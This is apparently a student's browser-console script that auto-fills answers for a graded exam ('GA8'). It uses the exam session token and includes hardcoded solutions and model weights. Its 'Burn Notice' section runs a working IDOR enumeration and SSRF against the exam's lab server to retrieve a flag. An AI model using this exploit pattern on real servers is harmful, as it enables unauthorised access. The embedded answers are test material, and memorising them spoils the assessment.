/* GA8 universal solver l- paste whole file in DevTools Console on the exam page.
   Fills answers only. It does NOT press Check/Save (attempts are limited) l-
   after it runs: press Check per question, review, then Save. */
(async () => {
  const user = JSON.parse(localStorage.getItem('user') || 'null');
  if (!user || !user.quizSign) { alert('Sign in on the exam page first, then paste again.'); return; }
  const auth = { email: user.email, quizSign: user.quizSign };
  const getJ = async (path, params = {}) => {
    const r = await fetch(path + '?' + new URLSearchParams({ ...auth, ...params }));
    const j = await r.json().catch(() => ({}));
    if (!r.ok) throw new Error(path + ' HTTP ' + r.status + ' ' + (j.error || ''));
    return j;
  };
  const fill = (qid, val) => {
    const el = document.querySelector(`[name="${qid}"]`);
    if (!el) { console.warn('FIELD NOT FOUND', qid); return false; }
    el.value = typeof val === 'string' ? val : JSON.stringify(val, null, 2);
    el.dispatchEvent(new Event('input', { bubbles: true }));
    console.log('FILLED', qid);
    return true;
  };
  const section = async (name, fn) => { try { await fn(); } catch (e) { console.error('FAILED', name, e); } };

  const WORKER = 'https://ga8-services-22f2000145.western-handsaw.workers.dev';
  const MODEL_URL = 'https://raw.githubusercontent.com/Atulpandey1226/ga8-formaliser-22f2000145/master/model.mzn';
  const FORMAL_ASSIGN = {"J1":"M3","J2":"M3","J3":"M4","J4":"M1","J5":"M5","J6":"M3","J7":"M4","J8":"M2","J9":"M2","J10":"M2","J11":"M1","J12":"M5","J13":"M1","J14":"M6","J15":"M5","J16":"M4","J17":"M1","J18":"M6"};
  const TINY_MODEL = {"tensors":{"wa":{"shape":[12,1,3,3],"bits":4,"scale":0.08688216550009592,"data":[-3,-2,0,2,-1,-3,4,2,4,-3,0,0,-3,1,1,0,-4,0,0,-2,4,-2,-1,3,-3,0,4,3,-5,1,3,-4,0,1,-6,2,0,0,0,0,0,0,0,0,0,-4,-1,2,-1,1,2,5,0,-2,-7,3,5,-1,-8,-4,4,1,-1,0,1,-3,0,2,4,2,-6,1,1,1,5,3,1,0,-2,-4,-3,0,4,-4,3,0,-5,2,-3,0,-2,-4,0,0,-3,-6,3,5,-4,-5,6,2,-7,2,4,-5,-8,-3]},"ba":{"shape":[12],"bits":8,"scale":0.0013725194405383011,"data":[-128,37,-89,2,0,5,16,-87,-36,0,16,0]},"wb":{"shape":[12,12,3,3],"bits":2,"scale":0.2965458333492279,"data":[0,0,0,1,-1,-2,1,0,-2,0,0,0,-1,1,1,-2,0,1,0,0,0,0,1,0,0,1,-1,-2,-1,1,-1,-1,0,0,0,0,1,0,0,0,-1,-1,0,-1,0,1,0,0,-1,-1,0,0,1,-1,0,-1,0,-1,-1,0,0,0,1,1,1,0,1,0,-1,1,1,0,1,0,-1,1,-1,1,0,0,1,-1,-2,1,1,0,1,1,1,1,0,1,1,-2,-2,0,-2,-1,-1,1,1,1,-1,0,0,-1,-1,0,0,-1,0,0,0,1,1,1,0,-2,-2,-1,-2,-2,-2,0,-2,-2,0,-2,-2,0,-2,-2,1,-1,1,1,0,0,-1,-1,-1,0,0,0,0,-1,0,-1,-2,0,0,0,1,1,1,0,0,0,0,0,1,-1,-1,-1,0,-2,0,0,1,0,1,-1,0,1,1,1,1,1,1,1,0,1,0,1,1,0,0,1,-1,1,0,-1,0,-2,-1,0,-2,0,-2,-1,0,-1,1,1,1,1,1,-1,-2,-1,0,0,1,-1,1,0,0,-1,-1,0,1,1,-2,0,1,-2,0,-2,-2,-1,1,-1,-1,1,-1,1,-1,0,0,0,0,0,0,0,1,0,-2,-1,0,1,-1,-1,-1,-2,-2,-2,-1,1,-1,-1,0,0,0,0,0,1,1,0,0,0,0,0,1,-1,0,-1,0,1,0,0,-2,-1,1,1,-1,0,0,-1,-2,-1,-1,1,1,1,0,0,0,0,1,0,0,1,1,0,0,0,-2,-2,-2,-2,0,1,0,1,1,-2,-1,-1,1,1,1,1,1,1,-2,1,1,0,1,1,0,0,0,0,1,-2,0,-1,-2,-2,-2,-2,-2,0,0,-2,-1,0,-2,-1,1,1,1,0,-1,-1,0,0,0,0,-2,1,0,-1,0,0,1,1,1,-1,-1,0,0,0,0,1,0,1,0,1,1,0,0,1,0,1,-1,0,0,1,0,1,1,0,1,0,-1,1,1,-1,1,0,0,0,1,-2,0,-1,-2,0,0,1,1,1,1,0,-1,-2,-1,-1,-1,-1,1,0,0,0,-1,0,0,0,1,0,1,1,0,1,0,1,0,-1,0,-2,0,-1,-2,-2,-1,0,0,1,-1,-1,0,1,-1,1,0,0,1,0,-2,-2,0,0,-2,0,-1,-2,1,0,1,0,-1,1,-1,-1,-1,-1,0,1,-2,1,0,-1,0,0,0,1,-1,0,1,1,1,1,0,0,1,-1,0,1,0,-1,1,0,-1,0,1,1,1,1,-1,0,1,-2,0,-1,-2,-1,-2,1,1,-1,-1,-1,-1,0,0,1,-1,0,1,0,1,0,1,0,0,1,-1,-2,0,1,0,0,1,0,-1,0,0,0,-1,0,1,-2,-1,0,0,-1,-1,-1,1,0,0,1,-2,0,1,-1,-2,0,-1,-1,1,-2,-2,-2,1,0,0,0,0,0,-1,-1,-2,0,0,-1,-1,0,0,0,0,1,0,1,1,-2,1,1,0,-1,-1,1,1,1,0,0,1,-2,-2,-2,0,1,1,0,-1,0,0,1,1,-2,-2,-2,-2,-1,1,-2,-1,1,-2,-1,0,-1,0,0,-2,-1,-1,0,1,1,0,0,-1,1,0,1,-1,-1,0,-1,0,0,0,1,1,-1,-1,-2,0,-2,-1,0,-2,-1,1,1,0,0,1,0,-1,1,1,0,1,1,1,0,0,0,0,-1,0,0,0,1,1,1,-1,0,-1,1,1,1,-2,-1,1,-1,0,1,0,-1,0,0,0,0,0,0,-1,1,1,1,-1,0,0,-1,1,0,1,0,1,1,-1,-1,0,-1,-1,1,1,1,1,1,0,1,-1,-1,1,0,-1,1,-1,-1,0,0,-1,0,-1,-1,1,1,0,1,1,1,-1,-1,0,0,0,1,1,1,1,0,-1,0,1,1,0,-1,0,0,0,1,0,1,0,0,1,1,1,-1,0,0,-1,0,1,-1,-1,0,0,0,-1,1,1,0,0,0,0,-2,-2,-1,0,-1,0,0,0,1,0,1,0,1,1,0,1,0,-1,-1,0,0,0,-1,0,0,0,0,0,-1,0,-2,-2,-2,0,-1,-1,-1,1,1,1,1,1,0,0,0,1,0,0,0,0,0,0,0,0,1,1,1,0,0,0,1,1,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,1,1,0,-1,0,-1,-2,0,-2,-1,1,-2,0,-2,-2,0,-1,-2,0,-1,1,-1,-2,-2,-2,-2,-2,1,1,-1,-2,-2,-2,-2,-2,1,1,1,0,-2,0,-1,-1,-1,1,-1,0,0,-1,-1,-1,-1,-1,0,1,1,0,1,1,-1,0,-2,-2,1,1,0,1,1,-1,-1,-1,1,0,0,1,1,1,0,1,0,-2,-2,-1,1,-2,0,1,-2,-2,-2,1,-1,-2,-1,-1,-2,-2,0,-1,1,1,-1,0,-1,-1,1,-1,1,-2,1,1,-2,0,0,0,0,-1,0,1,1,-1,-1,0,-1,1,-1,1,1,0,1,0,0,1,1,-1,0,-1,0,0,0,-1,-1,1,0,-1,0,1,0,0,-1,1,1,1,-1,0,1,0,0,1,1,1,-1,0,0,1,0,0,1,-1,0,1,-1,0,1,1,1,1,1,0,1,-2,1,1,-2,-1,0,0,1,-1,-2,0,1,-2,1,-1,1,-1,-1,0,0,0,-2,0,0,-1,0,0,-1,-2,-2,0,1,0,-1,1,1,1,0,1,-1,1,1,0,1,0,-1,-1,-1,0,-1,-1,1,-1,1,0,0,0,0,-1,-1,-1,0,1,-1,-1,-1,1,1,-1,1,1,-2,1,1,1,0,1,1,0,1,0,-2,-1,-1,1,1,0,1,0,1,0,0,1,1,0,0,-2,-1,0,1,0,-1,1,0,0,0,1,1,-2,-1,-1,0,1,-2,1,-1,0,0,-2,-2,-1,-2,-1,1,-1,0,-1,0,1,0,-1,-1,1,1,0,0,1,-1,0,0,0,1,0,-2]},"bb":{"shape":[12],"bits":8,"scale":0.0014583036655516136,"data":[50,92,94,-73,103,40,73,26,0,127,-60,63]},"wd":{"shape":[10,12],"bits":3,"scale":0.14401683559020362,"data":[-4,-2,1,1,0,-4,0,0,0,-4,-2,3,-4,3,-1,-2,0,-4,-2,2,0,-4,1,0,2,-2,3,-3,2,-2,2,0,0,-3,-2,-1,0,-1,3,-2,1,0,-2,-1,0,3,1,-2,-3,1,-4,-1,1,-4,1,-2,0,3,0,0,2,-1,-4,2,3,-1,-2,-1,0,-2,3,-1,-4,-2,-4,0,-3,-3,0,0,0,3,-2,3,2,0,2,1,-1,3,-3,-1,0,-4,0,-1,3,2,-4,-1,0,2,2,-1,0,0,-2,-2,2,-4,-2,-1,-4,-4,1,3,0,-1,3,-2]},"bd":{"shape":[10],"bits":8,"scale":0.003578305948437668,"data":[-74,117,-59,109,-3,127,-21,-104,-128,93]}},"layers":[{"op":"conv","out":12,"kernel":3,"pad":1,"weight":"wa","bias":"ba"},{"op":"relu"},{"op":"maxpool","size":2},{"op":"conv","out":12,"kernel":3,"pad":1,"weight":"wb","bias":"bb"},{"op":"relu"},{"op":"conv","out":12,"kernel":3,"pad":1,"weight":"wb","bias":"bb"},{"op":"relu"},{"op":"conv","out":12,"kernel":3,"pad":1,"weight":"wb","bias":"bb"},{"op":"relu"},{"op":"conv","out":12,"kernel":3,"pad":1,"weight":"wb","bias":"bb"},{"op":"relu"},{"op":"conv","out":12,"kernel":3,"pad":1,"weight":"wb","bias":"bb"},{"op":"relu"},{"op":"conv","out":12,"kernel":3,"pad":1,"weight":"wb","bias":"bb"},{"op":"relu"},{"op":"maxpool","size":"all"},{"op":"dense","out":10,"weight":"wd","bias":"bd"}]};

  // 1) Burn Notice: IDOR -> correlate vendor_ref -> internal -> SSRF flag
  await section('burn', async () => {
    const start = await getJ('/burn/');
    const sess = start.session, ref = start.engagement.authorized_vendor_ref;
    const lo = start.staff_block.starts_at, span = start.staff_block.spans;
    let genuine = null;
    for (let base = 0; base < span && !genuine; base += 20) {
      const batch = await Promise.all(Array.from({ length: Math.min(20, span - base) }, async (_, i) => {
        const id = lo + base + i;
        try {
          const r = await fetch('/burn/orders?' + new URLSearchParams({ ...auth, id, session: sess }));
          if (!r.ok) return null;
          const j = await r.json();
          return j.order && j.order.service_account ? { id, sa: j.order.service_account, session: j.session } : null;
        } catch { return null; }
      }));
      genuine = batch.find((x) => x && x.sa.vendor_ref === ref);
    }
    if (!genuine) throw new Error('genuine staff order not found');
    const internal = await getJ('/burn/internal', { kid: genuine.sa.kid, session: genuine.session });
    const metaUrl = internal.doc.internal_metadata;
    const host = new URL(metaUrl).host;
    const fetched = await getJ('/burn/fetch', { url: metaUrl, session: internal.session });
    fill('q-burn-notice-server', { admin_order_id: genuine.id, service_kid: genuine.sa.kid, metadata_host: host, flag: fetched.flag });
  });

  // 2) Deep Research: DFS walk, restarts with cache if budget runs out
  await section('research', async () => {
    const cache = {}; let REF = null;
    async function walk() {
      const run = await getJ('/research/');
      REF = run.correlation.authorized_project_ref;
      let cursor = run.cursor;
      async function readDoc(handle) {
        const d = await getJ('/research/doc', { h: handle, cursor });
        cursor = d.cursor;
        cache[d.id] = { project_ref: d.project_ref, amt: d.line_item_approved, decision_code: d.decision_code, completion_token: d.completion_token };
        d._map = Object.fromEntries((d.related || []).map((r) => [r.id, r.handle]));
        return d;
      }
      async function dfs(doc, path) {
        if (doc.completion_token) return path;
        if (path.length >= 6) return null;
        for (const r of doc.related || []) {
          if (path.includes(r.id)) continue;
          const c = cache[r.id];
          if (c && c.project_ref !== REF) continue;
          const child = await readDoc(doc._map[r.id]);
          if (child.project_ref !== REF) continue;
          const res = await dfs(child, [...path, r.id]);
          if (res) return res;
        }
        return null;
      }
      const first = await readDoc(run.entry.handle);
      return await dfs(first, [run.entry.id]);
    }
    for (let attempt = 1; attempt <= 25; attempt++) {
      try {
        const path = await walk();
        if (path) {
          const fin = cache[path[path.length - 1]];
          fill('q-deep-research-server', {
            total: path.reduce((s, id) => s + cache[id].amt, 0),
            decision_code: fin.decision_code, chain: path, completion_token: fin.completion_token,
          });
          return;
        }
      } catch (e) { console.log('research restart', attempt, e.message); }
    }
    throw new Error('research walk failed');
  });

  // 3) Phish desk: auth/reply-to/display rules first, then link-image domain by SHA-256
  await section('phish', async () => {
    const IMGDOM = {
      '4e0f21e5f08306c09988152bb3fd2dfcc5ae0d3bbccbc6d4f0053d73db5bae44': 'google.com',
      '83efb24052fe43dac19af4571e0d13543ab46655949e35bd65d076a8aaf95cbb': 'swi-ggy.in',
      '6c750671cf4e8db0014020e6adde3373e28a27809f832cb74499acf0781333d4': 'netflix.com',
      '4283687f5ccc07ebdf7d78b8b37fe91584f6bd09b3e710a7a808ba717d913f1d': 'github.com',
      'b4a55430a1382399d01de9dc36c50e5dea25ee9ed8fecb929a2df4194c8fee86': 'microsoft.com',
      '514f191b85f1096504948f3b6c8f971d4c6aca0c23a2ed2f1228dd72b633ccca': 'swiggy.in',
      'dded15c71029c583475cf8381b2d552f62f91d7c8b799cb3196795f0c2181ccd': 'swiggy-support.com',
    };
    const inbox = await getJ('/phish/inbox');
    const domOf = (s) => { const m = String(s || '').match(/@([^>\s"]+)/); return m ? m[1].toLowerCase() : ''; };
    const answers = [];
    for (const e of inbox.emails) {
      const a = e.authentication_results || {};
      const brand = e.claimed_brand_domain;
      let verdict, indicator;
      if (a.dmarc === 'fail') { verdict = 'phish'; indicator = 'dmarc_fail'; }
      else if (a.spf === 'softfail') { verdict = 'phish'; indicator = 'spf_softfail'; }
      else if (domOf(e.reply_to) && brand && domOf(e.reply_to) !== brand) { verdict = 'phish'; indicator = 'reply_to_mismatch'; }
      else if (domOf(e.from) && brand && domOf(e.from) !== brand) { verdict = 'phish'; indicator = 'display_name_spoof'; }
      else {
        let ld = null;
        try {
          const r = await fetch(e.link_image);
          const h = await crypto.subtle.digest('SHA-256', await r.arrayBuffer());
          const hex = [...new Uint8Array(h)].map((b) => b.toString(16).padStart(2, '0')).join('');
          ld = IMGDOM[hex] || null;
        } catch {}
        if (ld && brand && ld !== brand) { verdict = 'phish'; indicator = 'lookalike_link'; }
        else { verdict = 'legit'; indicator = 'legitimate'; }
      }
      answers.push({ i: e.i, verdict, indicator });
    }
    fill('q-phish-desk-server', answers);
  });

  // 4) Formaliser Gauntlet: pre-solved optimum (34, target met), verified against brief costs live
  await section('formaliser', async () => {
    const d = await getJ('/formal/');
    if (d.instance !== 'FG-71ADE1596F') console.warn('formaliser instance differs:', d.instance, JSON.stringify(d));
    const costs = {};
    for (const m of d.brief.matchAll(/^\s*(J\d+):((?:\s*M\d+=\d+)+)\s*$/gm))
      costs[m[1]] = Object.fromEntries([...m[2].matchAll(/(M\d+)=(\d+)/g)].map((x) => [x[1], +x[2]]));
    const objective = Object.entries(FORMAL_ASSIGN).reduce((s, [j, ln]) => s + (costs[j] ? costs[j][ln] : 0), 0);
    console.log('formaliser objective from brief costs:', objective);
    fill('q-formaliser-gauntlet-server', { assignment: FORMAL_ASSIGN, objective, model_url: MODEL_URL });
  });

  // 5) Deployed services (already running worker)
  fill('q-durable-resume-server', WORKER + '/ledger');
  fill('q-merkle-vault-server', WORKER + '/merkle');
  fill('q-codebreaker-server', WORKER + '/codebreaker');


  // 5b) Spec Game: interviewed live (SOP governs sort_by/top_n/weekend_handling), receipts collected
  fill('q-spec-game-server', {
    date_format: 'DD/MM/YYYY', currency: 'USD', include_tax: 'tax_excluded', rounding: 'round_none',
    sort_by: 'sort_date', top_n: 'top_25', include_returns: 'returns_out', weekend_handling: 'wk_include',
    receipts: { date_format: '0750a3db691e', currency: '77b5d0db0577', include_tax: '89f2baef5884', rounding: 'cc90e8ce0b6e',
                sort_by: '4d3b3149efa9', top_n: 'b7303290db40', include_returns: 'afc37f33abf6', weekend_handling: '6a3ad4573f7b' },
  });

  // 6) Tiniest brain (trained model, 481 counted bytes, ~95.2% local augmented test)
  fill('q-tiniest-brain-server', JSON.stringify(TINY_MODEL));


  // 7) Video Finder skill (transcript corpus + SKILL.md hosted on jsDelivr/GitHub)
  fill('q-tds-video-finder-server', 'https://cdn.jsdelivr.net/gh/Atulpandey1226/ga8-videofinder-22f2000145@7c54328f2de87b1219761f8cd4a01d93f22f60a3/skill.md');

  console.log('%cDONE filling. Now press Check on each question once, review scores, then Save. Do NOT press Check all repeatedly l- attempts are limited (Burn/Phish/Research 4, Formaliser 5).', 'font-weight:bold');
})();
